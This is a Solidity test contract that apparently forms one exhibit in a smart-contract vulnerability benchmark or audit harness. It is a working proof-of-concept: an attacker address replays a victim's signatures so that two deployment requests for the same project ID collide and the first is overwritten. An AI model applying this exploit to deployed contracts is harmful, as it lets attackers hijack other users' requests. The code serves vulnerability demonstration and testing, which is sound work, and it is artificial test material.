// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L02_r1 is ExhibitHarness {
    function _sign(bytes32 pid, string memory prop, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address signer = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);
        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("collision-project");
        string memory prop = "base64Proposal";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";

        bytes memory sig1 = _sign(pid, prop, url1);
        bytes memory sig2 = _sign(pid, prop, url2);

        vm.prank(attacker);
        (bool ok1, bytes memory ret1) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequestWithSig(bytes32,string,string,bytes)",
                pid, prop, url1, sig1
            )
        );
        assertTrue(ok1, "first WithSig call failed");
        bytes32 req1 = abi.decode(ret1, (bytes32));

        vm.prank(attacker);
        (bool ok2, bytes memory ret2) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequestWithSig(bytes32,string,string,bytes)",
                pid, prop, url2, sig2
            )
        );
        assertTrue(ok2, "second WithSig call failed - overwrite not possible");
        bytes32 req2 = abi.decode(ret2, (bytes32));

        assertEq(req1, req2, "requestID did not collide");
    }
}
